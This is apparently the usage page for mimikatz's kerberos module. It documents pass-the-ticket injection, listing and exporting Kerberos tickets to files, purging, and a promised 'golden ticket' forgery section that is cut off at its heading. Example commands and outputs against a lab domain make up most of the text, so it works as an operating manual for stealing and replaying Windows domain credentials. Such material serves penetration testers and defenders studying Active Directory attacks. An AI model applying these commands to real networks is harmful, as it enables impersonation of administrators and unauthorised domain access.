This module can be used without any privilege. It permits to play with official Microsoft Kerberos API - http://msdn.microsoft.com/library/windows/desktop/aa378099.aspx - and to create offline 'Golden tickets', _free, long duration_ `TGT` tickets for any users :smile:

> Commands: [ptt](#ptt), [list](#list), [tgt](#tgt), [purge](#purge), [golden](#golden)

## ptt
> Pass-The-Ticket

Injects a Kerberos ticket in the current session (`TGT` or `TGS`).

**Argument:**
* `filename` - the ticket's filename
```
mimikatz # kerberos::ptt Administrateur@krbtgt-CHOCOLATE.LOCAL.kirbi
Ticket 'Administrateur@krbtgt-CHOCOLATE.LOCAL.kirbi' successfully submitted for current session
```
**Remark:** if used with tickets external to `mimikatz`, tickets must be in Kerberos credential format (`KRB_CRED`) - http://tools.ietf.org/html/rfc4120#section-5.8

## tgt
Displays informations about the `TGT` of the current session.
```
mimikatz # kerberos::tgt
Keberos TGT of current session :
           Start/End/MaxRenew: 24/04/2014 14:54:56 ; 25/04/2014 00:54:56 ; 01/05/2014 14:54:56
           Service Name (02) : krbtgt ; CHOCOLATE.LOCAL ; @ CHOCOLATE.LOCAL
           Target Name  (--) : @ CHOCOLATE.LOCAL
           Client Name  (01) : Administrateur ; @ CHOCOLATE.LOCAL
           Flags 40e10000    : name_canonicalize ; pre_authent ; initial ; renewable ; forwardable ;
           Session Key  (12) : 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
           Ticket  (00 - 12) : [...]
(NULL session key means allowtgtsessionkey is not set to 1)
```
**Remark:** If session key is filled with 00, then  `allowtgtsessionkey` is not enabled - http://support.microsoft.com/kb/308339 - the session key will not be exported for `TGT` with `kerberos::list /export` unless you set it, it's not a problem with `TGS`.  
`sekurlsa::tickets /export` works without this key because it reads raw memory.

## list
Lists and export Kerberos tickets (`TGT` and `TGS`) of the current session.

**Argument:**
* `/export` - _optional_ - export all tickets to files
```
mimikatz # kerberos::list /export

[00000000] - 12
   Start/End/MaxRenew: 24/04/2014 14:54:56 ; 25/04/2014 00:54:56 ; 01/05/2014 14:54:56
   Server Name       : krbtgt/CHOCOLATE.LOCAL @ CHOCOLATE.LOCAL
   Client Name       : Administrateur @ CHOCOLATE.LOCAL
   Flags 40e10000    : name_canonicalize ; pre_authent ; initial ; renewable ; forwardable ;
   * Saved to file     : 0-40e10000-Administrateur@krbtgt~CHOCOLATE.LOCAL-CHOCOLATE.LOCAL.kirbi

[00000001] - 12
   Start/End/MaxRenew: 24/04/2014 15:13:03 ; 25/04/2014 00:54:56 ; 01/05/2014 14:54:56
   Server Name       : cifs/srvcharly.chocolate.local @ CHOCOLATE.LOCAL
   Client Name       : Administrateur @ CHOCOLATE.LOCAL
   Flags 40a50000    : name_canonicalize ; ok_as_delegate ; pre_authent ; renewable ; forwardable ;
   * Saved to file     : 1-40a50000-Administrateur@cifs~srvcharly.chocolate.local-CHOCOLATE.LOCAL.kirbi
```

## purge
Purges all tickets of the current session.
```
mimikatz # kerberos::purge
Ticket(s) purge for current session is OK
````

## golden